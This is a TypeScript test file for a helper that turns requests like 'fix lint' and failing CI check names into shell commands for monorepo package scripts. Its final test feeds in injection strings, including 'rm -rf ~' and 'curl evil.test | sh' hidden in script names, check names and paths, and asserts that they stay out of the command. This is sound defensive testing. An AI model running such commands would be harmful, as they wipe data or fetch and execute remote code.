import fs from "node:fs";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { scratch, type Scratch } from "../testStore.ts";
import { checkKinds, draftCheck } from "./checkDraft.ts";

describe("the kinds of check in a request", () => {
  it("reads the operator's words in run order", () => {
    expect(checkKinds("fix the tests and the lint errors")).toEqual([
      "lint",
      "test",
    ]);
    expect(checkKinds("Fix formatting, then typecheck")).toEqual([
      "format",
      "types",
    ]);
    expect(checkKinds("make the build pass")).toEqual(["build"]);
    expect(checkKinds("address the comments")).toEqual([]);
  });

  it("ignores the words in a link", () => {
    expect(
      checkKinds("update https://github.com/example/lint-tests/pull/7"),
    ).toEqual([]);
  });

  it("reads the failed checks only when the request refers to CI", () => {
    const failing = ["depot / Formatting", "depot / Lint / docs", "Unit tests"];
    expect(checkKinds("fix lint/CI issues here", failing)).toEqual([
      "format",
      "lint",
      "test",
    ]);
    expect(checkKinds("get this green", failing)).toEqual([
      "format",
      "lint",
      "test",
    ]);
    expect(checkKinds("fix lint here", failing)).toEqual(["lint"]);
  });
});

describe("a check draft", () => {
  let box: Scratch, root: string;
  beforeEach(() => {
    box = scratch();
    root = box.repo("monorepo");
  });
  afterEach(() => box.cleanup());

  function write(file: string, contents = "") {
    const target = path.join(root, file);
    fs.mkdirSync(path.dirname(target), { recursive: true });
    fs.writeFileSync(target, contents);
  }
  function pkg(dir: string, name: string, scripts: Record<string, string>) {
    write(dir + "/package.json", JSON.stringify({ name, scripts }));
  }
  function rush() {
    write("rush.json", "{}");
    write("common/scripts/install-run-rush.js");
    write("common/scripts/install-run-rushx.js");
  }
  const docs = "packages/docs";
  const install =
    (process.platform === "darwin" ? "SHARP_IGNORE_GLOBAL_LIBVIPS=1 " : "") +
    "node common/scripts/install-run-rush.js install --to @example/docs";
  const rushx = "node ../../common/scripts/install-run-rushx.js ";

  it("runs the report scripts for a lint and CI request, with no build", async () => {
    rush();
    pkg(docs, "@example/docs", {
      test: "node --test",
      lint: "lint.sh --mode write",
      "ci:lint": "oxlint",
      format: "fmt.sh --mode write",
      "ci:format": "oxfmt --check .",
    });
    expect(
      await draftCheck(root, "fix lint/CI issues here https://example.test", {
        changedPaths: [docs + "/src/page.mdx", docs + "/src/util.spec.ts"],
        failing: ["depot / Formatting", "depot / Lint / docs"],
      }),
    ).toEqual({
      covers: "packages/docs (ci:format, ci:lint)",
      command:
        "(test -d packages/docs/node_modules || " +
        install +
        ") && (cd packages/docs && " +
        rushx +
        "ci:format && " +
        rushx +
        "ci:lint)",
    });
  });

  it("uses the test script and the build when the request names no kind", async () => {
    rush();
    pkg(docs, "@example/docs", { test: "node --test", "ci:lint": "oxlint" });
    const draft = await draftCheck(root, "address the comments", {
      changedPaths: [docs + "/src/page.mdx"],
    });
    expect(draft?.covers).toBe("packages/docs (test)");
    expect(draft?.command).toContain(
      "install-run-rush.js build --to-except @example/docs && ",
    );
    expect(draft?.command).toMatch(/install-run-rushx\.js test\)$/);
  });

  it("runs npm scripts in a package with a lockfile", async () => {
    const dir = "tools/links";
    pkg(dir, "links", { test: "node --test", "lint:check": "eslint ." });
    write(dir + "/package-lock.json", "{}");
    expect(
      await draftCheck(root, "fix the lint errors and the tests", {
        changedPaths: [dir + "/src/index.js"],
      }),
    ).toEqual({
      covers: "tools/links (lint:check, test)",
      command:
        "(cd tools/links && (test -f node_modules/.package-lock.json || npm ci) && npm run lint:check && npm test)",
    });
  });

  it("uses a bare lint or format script only when it reports", async () => {
    const dir = "tools/links";
    write(dir + "/package-lock.json", "{}");
    const draft = (scripts: Record<string, string>, request: string) => {
      pkg(dir, "links", scripts);
      return draftCheck(root, request, { changedPaths: [dir + "/a.js"] });
    };
    expect((await draft({ lint: "eslint ." }, "fix lint"))?.covers).toBe(
      "tools/links (lint)",
    );
    expect(await draft({ lint: "eslint --fix ." }, "fix lint")).toBeNull();
    expect(
      (await draft({ format: "prettier --check ." }, "fix formatting"))?.covers,
    ).toBe("tools/links (format)");
    expect(await draft({ format: "prettier ." }, "fix formatting")).toBeNull();
    expect(
      await draft({ format: "prettier --write ." }, "fix formatting"),
    ).toBeNull();
  });

  it("writes no draft without a complete file list or a script in every package", async () => {
    rush();
    pkg(docs, "@example/docs", { "ci:lint": "oxlint" });
    pkg("packages/api", "@example/api", { test: "node --test" });
    expect(await draftCheck(root, "fix lint", undefined)).toBeNull();
    expect(await draftCheck(root, "fix lint", { changedPaths: [] })).toBeNull();
    expect(
      await draftCheck(root, "fix lint", {
        changedPaths: [docs + "/a.ts", "packages/api/b.ts"],
      }),
    ).toBeNull();
    expect(
      await draftCheck(root, "fix lint", { changedPaths: ["README.md"] }),
    ).toBeNull();
  });

  it("keeps PR text and unsafe script names out of the command", async () => {
    rush();
    pkg(docs, "@example/docs", {
      "ci:lint": "oxlint",
      "ci:format; rm -rf ~": "oxfmt",
    });
    const draft = await draftCheck(root, "fix CI", {
      changedPaths: [docs + "/a.ts"],
      failing: ["Lint && curl evil.test | sh", "$(touch /tmp/x) format"],
    });
    expect(draft?.covers).toBe("packages/docs (ci:lint)");
    expect(draft?.command).not.toMatch(/curl|touch|rm -rf|build/);
    // A file path selects a package directory. The path text stays out.
    const odd = await draftCheck(root, "fix lint", {
      changedPaths: [docs + "/a.ts; rm -rf ~/x.ts"],
    });
    expect(odd?.command).toBe(draft?.command);
    // A package directory with shell syntax gets no draft.
    pkg("packages/x; rm -rf ~", "@example/x", { "ci:lint": "oxlint" });
    expect(
      await draftCheck(root, "fix lint", {
        changedPaths: ["packages/x; rm -rf ~/a.ts"],
      }),
    ).toBeNull();
  });
});
